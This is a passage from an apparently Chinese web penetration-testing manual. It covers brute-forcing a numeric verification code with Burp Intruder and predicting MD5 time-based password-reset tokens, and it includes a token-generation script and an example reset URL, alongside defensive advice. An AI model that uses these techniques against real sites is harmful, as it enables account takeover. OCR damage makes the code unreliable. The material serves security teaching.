<table><tr><td colspan="10">p Project Intruder Repeater Window Help</td><td></td><td></td><td></td><td></td></tr><tr><td>ashboard</td><td>Target</td><td>Proxy</td><td>Intruder</td><td>Repeater</td><td>Sequencer</td><td>Decoder</td><td>Comparator</td><td>Extender</td><td>Project options</td><td>User options</td><td>CO2</td><td></td><td></td></tr><tr><td>2</td><td>...</td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td></tr><tr><td>target</td><td>Positions</td><td>Payloads</td><td>Options</td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td></tr><tr><td colspan="14">Payload Sets</td></tr><tr><td colspan="14">You can define one or more payload sets. The number of payload sets depends on the</td></tr><tr><td>Payload set:</td><td>1</td><td colspan="12">Payload count: 900,000</td></tr><tr><td>Payload type:</td><td>Numbers</td><td colspan="12">Request count: 900,000</td></tr><tr><td>3882</td><td>103881</td><td>200</td><td>772</td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td></tr><tr><td>0</td><td>200</td><td>771</td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td></tr><tr><td>1</td><td>200</td><td>771</td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td></tr><tr><td>2</td><td>200</td><td>771</td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td></tr><tr><td>3</td><td>200</td><td>771</td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td></tr><tr><td>4</td><td>200</td><td>771</td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td></tr><tr><td>5</td><td>200</td><td>771</td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td></tr><tr><td>6</td><td>200</td><td>771</td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td></tr><tr><td>7</td><td>200</td><td>771</td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td></tr><tr><td>8</td><td>200</td><td>771</td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td></tr><tr><td>9</td><td>200</td><td>771</td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td></tr><tr><td>Request</td><td>Response</td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td></tr><tr><td>Raw</td><td>Headers</td><td>Hex</td><td>Render</td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td></tr><tr><td colspan="14">HTTP/1.1 200 OK
Date: Sun, 11 Jul 2021 09:56:40 GMT
Server: Apache/2.4.7 (Ubuntu)
X-Powered-By: PHP/5.5.9-lubuntu4.27
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate, post-check=0, pre-check=0
Pragma: no-cache
Yary: Accept-Encoding
Content-Length: 423
Connection: close
Content-Type: text/html</td></tr><tr><td colspan="14">code 正确:
&lt;eta channel=&quot;UTF-8&quot;&gt;
&lt;h5&gt;伪随机漏洞&lt;/h5&gt;
&lt;@只能测试 13688888888&lt;/@&gt;
&lt;form method=&quot;post&quot; action=&quot;?”tel=&quot;&quot;&gt;</td></tr></table>

# 20.4. 伪随机数防御方案

1.使用安全性高的随机码，保证随机码是唯一的。 

2.在随用伪随机码进行程序验证时，设置提交的次数，超过指定的次数进行销毁。 

3.在一段时间内的次数进行限定，超过无效。 

# 21. 密码找回漏洞

# 21.1. 密码找回漏洞描述

为了防止用户遗忘密码，大多数网站都提供了找回密码功能。常见的找回密码方式有：邮箱找回密码、 根据密码保护问题找回密码、根据手机号码找回密码等。虽然这些方式都可以找回密码，但实现方式各不 相同。无论是哪种密码找回方式，在找回密码时，除了自己的用户密码，如果还能找回其他用户的密码， 就存在密码找回漏洞。 

# 21.2. 密码找回漏洞代码分析

从源码中发现 

function create_pass($username,$email){ 

$token=md5(time().$username.$email); 

return $token; 

} 

这个函数是可预测。时间加上账号和密码进行 md5 

![](image_渗透测试手册WEB安全漏洞/b266c42608aa22e5e640517ae2ddd1c64eb95acf0e24228f2846871bdd124a03.jpg)


![](image_渗透测试手册WEB安全漏洞/3d446a586c067c505deb7920f0e554b4a857428a6b8af6b828ce33b86b5618c0.jpg)


从代码中也可以看出 修改用户的密码是根据 token来修改的，所以知道 token的值就可以修改密码。 

# 21.3. 密码找回攻击

主要看这个函数是否可以预测 

function create_pass(\ $username,\$ email){ \ $token$ = $md5(time(   ).\$ username.\ $email); return \$ token;   
}   
time是每一秒都会改变https://tool.lu/timestamp/ 

md5(当前时间戳 +用户名) 生成 token 原理 

当前面条件 都通过之后就可以 生成token 

我们在提交 key的之前 生成一分钟或者一个小时以内的 token 用脚本去访问每一个链接 

http://www.webtester.com/forget.php?c=send&token=5f40ea6af1d051a41bbfd307b75b5c08 

假如存在的 token就可以修改密码。 

这个是根据这套程序生成一小时的 token 

```txt
<?php 
```

```javascript
function create_pass(\(username,\)email){  
    \)token=md5(time().username.\(email);  
    return \)token;  
}  
for(\(i=1;\)i<=3600;\(i++){  
    \)timex= create_pass('admin','moon@moonsec.com');  
    write_file(\(timex\.\"\n");  
    echo \)i\.\"\r\n";  
    sleep(1);  
}  
function write_file(\(c){  
    fwrite(fopen("time.txt", "a+"), \)c);  
} 
```

# 21.4. 密码找回防御方案

1、验证码爆破的，从验证码有效期和请求次数进行限制； 

2、token验证之类的，不要直接返回给用户； 

3、修改加密算法和加密内容，一定要是强加密，也要做到增加猜解难度或密文不可猜解； 

4、用户身份验证一定要在后端实现； 

5、在最后一步修改密码的动作时，一定要校验帐号是否通过了验证、短信与手机号是否对应、发送短信与 已校验帐号不要使用同一个 session名称； 

6、非常重要的一点：上线前一定要经过安全测试！！ 

